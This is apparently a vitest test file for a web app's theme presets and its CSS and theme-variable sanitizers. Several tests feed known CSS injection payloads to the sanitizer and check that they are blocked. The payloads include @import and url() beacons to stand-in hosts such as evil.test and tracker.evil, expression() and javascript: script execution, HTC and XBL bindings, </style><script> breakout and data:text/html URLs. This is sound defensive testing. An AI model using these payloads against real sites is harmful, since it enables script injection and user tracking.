/**
 * Tests for curated Tavern theme presets, custom CSS sanitization, and
 * theme variable validation.
 */
import { describe, expect, it } from 'vitest'
import {
  createBuiltinThemePresets,
  MAX_CUSTOM_CSS_BYTES,
  sanitizeTavernCustomCss,
  sanitizeThemeVariables,
  TAVERN_THEME_TOKEN_KEYS,
} from '../src/theme-presets.ts'

const EXPECTED_IDS = [
  'preset-midnight-tavern',
  'preset-parchment-codex',
  'preset-ink-scroll',
  'preset-cyber-neon',
  'preset-soft-slate',
] as const

describe('createBuiltinThemePresets', () => {
  const presets = createBuiltinThemePresets(1_700_000_000_000)

  it('returns the five curated presets with deterministic unique ids', () => {
    expect(presets.map(p => p.id)).toEqual([...EXPECTED_IDS])
    expect(new Set(presets.map(p => p.id)).size).toBe(5)
    expect(presets.every(p => p.updatedAt === 1_700_000_000_000)).toBe(true)
    expect(createBuiltinThemePresets(1_700_000_000_000)).toEqual(presets)
  })

  it('uses valid dark/light modes matching each curated theme', () => {
    expect(presets.map(p => p.mode)).toEqual(['dark', 'light', 'light', 'dark', 'dark'])
    expect(presets.every(p => p.mode === 'dark' || p.mode === 'light')).toBe(true)
  })

  it('supplies every typography and color token plus a valid reader mode', () => {
    for (const preset of presets) {
      for (const key of TAVERN_THEME_TOKEN_KEYS) {
        expect(preset.variables[key], `${preset.id} missing ${key}`).toBeTruthy()
      }
      expect(['chat', 'novel']).toContain(preset.variables['--tavern-reader-mode'])
      expect(preset.variables['--tavern-font-size']).toMatch(/^\d+px$/u)
      expect(preset.variables['--tavern-line-height']).toMatch(/^\d+(?:\.\d+)?$/u)
    }
  })

  it('only emits safe custom-property keys and safe variable values', () => {
    for (const preset of presets) {
      expect(sanitizeThemeVariables(preset.variables)).toEqual(preset.variables)
    }
  })
})

describe('sanitizeTavernCustomCss', () => {
  it('passes clean CSS through intact with no blocked patterns', () => {
    const css = ':root { --tavern-accent: #d9a45c; color: #eee; font-size: 16px; }'
    const result = sanitizeTavernCustomCss(css)
    expect(result.css).toBe(css)
    expect(result.blockedPatterns).toEqual([])
  })

  it('allows safe data:image/png;base64 and local fragment url() references', () => {
    const css = '.bg { background: url(data:image/png;base64,iVBORw0KGgo=); } .icon { mask: url(#clip); }'
    const result = sanitizeTavernCustomCss(css)
    expect(result.css).toBe(css)
    expect(result.blockedPatterns).toEqual([])
  })

  it('blocks @import external stylesheet loading', () => {
    const result = sanitizeTavernCustomCss('@import url(https://evil.test/x.css); .a { color: red; }')
    expect(result.css).not.toContain('@import')
    expect(result.css).not.toContain('evil.test')
    expect(result.css).toContain('.a { color: red; }')
    expect(result.blockedPatterns).toContain('@import')
  })

  it('blocks comment-split expression() obfuscation', () => {
    const result = sanitizeTavernCustomCss('.a { width: exp/**/ression(alert(1)); color: red; }')
    expect(result.css.toLowerCase()).not.toContain('expression(')
    expect(result.css).not.toContain('alert(1)')
    expect(result.css).toContain('color: red;')
    expect(result.blockedPatterns).toContain('expression()')
  })

  it('blocks javascript: url()', () => {
    const result = sanitizeTavernCustomCss('background: url(javascript:alert(1))')
    expect(result.css.toLowerCase()).not.toContain('javascript:')
    expect(result.css).not.toContain('alert(1)')
    expect(result.blockedPatterns).toContain('unsafe-url()')
  })

  it('blocks quoted https:// tracker url() beacons', () => {
    const result = sanitizeTavernCustomCss('background: url("https://tracker.evil/leak?k=1")')
    expect(result.css).not.toContain('tracker.evil')
    expect(result.blockedPatterns).toContain('unsafe-url()')
  })

  it('blocks protocol-relative external url()', () => {
    const result = sanitizeTavernCustomCss('background: url(//evil.test/x.png)')
    expect(result.css).not.toContain('evil.test')
    expect(result.blockedPatterns).toContain('unsafe-url()')
  })

  it('blocks behavior: HTC execution and its url()', () => {
    const result = sanitizeTavernCustomCss('div { behavior: url(xss.htc); color: blue; }')
    expect(result.css.toLowerCase()).not.toContain('behavior')
    expect(result.css).not.toContain('xss.htc')
    expect(result.css).toContain('color: blue;')
    expect(result.blockedPatterns).toContain('behavior:')
  })

  it('blocks -moz-binding: XBL execution', () => {
    const result = sanitizeTavernCustomCss('div { -moz-binding: url("https://evil.test/x.xml#xss"); }')
    expect(result.css.toLowerCase()).not.toContain('-moz-binding')
    expect(result.css).not.toContain('evil.test')
    expect(result.blockedPatterns).toContain('-moz-binding:')
  })

  it('blocks </style><script> HTML breakout sequences', () => {
    const result = sanitizeTavernCustomCss('</style><script>alert(1)</script> .a { color: red; }')
    expect(result.css.toLowerCase()).not.toContain('<script')
    expect(result.css.toLowerCase()).not.toContain('</style>')
    expect(result.css).not.toContain('alert(1)')
    expect(result.css).toContain('.a { color: red; }')
    expect(result.blockedPatterns).toContain('html-breakout')
  })

  it('blocks data:text/html url() payloads', () => {
    const result = sanitizeTavernCustomCss('background: url(data:text/html;base64,PHNjcmlwdD4=)')
    expect(result.css.toLowerCase()).not.toContain('data:text/html')
    expect(result.blockedPatterns).toContain('unsafe-url()')
  })

  it('blocks @charset and @namespace at-rules', () => {
    const result = sanitizeTavernCustomCss('@charset "UTF-8"; @namespace svg url(http://www.w3.org/2000/svg); .a { color: red; }')
    expect(result.css).not.toContain('@charset')
    expect(result.css).not.toContain('@namespace')
    expect(result.blockedPatterns).toContain('@charset')
    expect(result.blockedPatterns).toContain('@namespace')
  })

  it('truncates oversized CSS to MAX_CUSTOM_CSS_BYTES', () => {
    const oversized = `.a { content: "${'x'.repeat(40_000)}"; }`
    const result = sanitizeTavernCustomCss(oversized)
    expect(result.css.length).toBe(MAX_CUSTOM_CSS_BYTES)
    expect(result.blockedPatterns).toContain('max-length')
  })

  it('handles an adversarial CSS injection matrix without leaking dangerous tokens', () => {
    const vectors = [
      '@import url(https://evil.test/x.css)',
      'exp/**/ression(alert(1))',
      'background: url(javascript:alert(1))',
      'background: url("https://tracker.evil/leak?k=1")',
      'background: url(//evil.test/x.png)',
      'behavior: url(xss.htc)',
      '-moz-binding: url(https://evil.test/x.xml#xss)',
      '</style><script>alert(1)</script>',
      'url(data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)',
    ]
    for (const vector of vectors) {
      const result = sanitizeTavernCustomCss(vector)
      expect(result.blockedPatterns.length, `unblocked vector: ${vector}`).toBeGreaterThan(0)
      expect(result.css.toLowerCase()).not.toContain('javascript:')
      expect(result.css.toLowerCase()).not.toContain('expression(')
      expect(result.css.toLowerCase()).not.toContain('@import')
      expect(result.css.toLowerCase()).not.toContain('<script')
      expect(result.css.toLowerCase()).not.toContain('</style>')
      expect(result.css.toLowerCase()).not.toContain('vbscript:')
      expect(result.css.toLowerCase()).not.toContain('data:text/html')
      expect(result.css).not.toContain('evil.test')
      expect(result.css).not.toContain('tracker.evil')
      expect(result.css.length).toBeLessThanOrEqual(MAX_CUSTOM_CSS_BYTES)
    }
  })
})

describe('sanitizeThemeVariables', () => {
  it('keeps valid custom-property keys and trims values', () => {
    const result = sanitizeThemeVariables({ '--tavern-accent': '  #d9a45c  ', '--custom_1': ' ok ' })
    expect(result).toEqual({ '--tavern-accent': '#d9a45c', '--custom_1': 'ok' })
  })

  it('rejects non-custom-property keys and malformed key names', () => {
    const result = sanitizeThemeVariables({
      color: 'red',
      '--': 'bad',
      '-tavern-accent': 'bad',
      '--a;b': 'bad',
      [`--${'x'.repeat(65)}`]: 'bad',
      '--tavern-ok': '#fff',
    })
    expect(result).toEqual({ '--tavern-ok': '#fff' })
  })

  it('rejects breakout, url(), expression(), and javascript: values', () => {
    const result = sanitizeThemeVariables({
      '--a': 'red; position: fixed',
      '--b': 'red } body { display: none',
      '--c': 'url(https://evil.test/x.png)',
      '--d': 'expression(alert(1))',
      '--e': 'javascript:alert(1)',
      '--f': '<script>alert(1)</script>',
      '--g': 'safe-value',
    })
    expect(result).toEqual({ '--g': 'safe-value' })
  })

  it('caps each variable value at 200 characters', () => {
    const result = sanitizeThemeVariables({ '--long': 'a'.repeat(500) })
    expect(result['--long']?.length).toBe(200)
  })
})
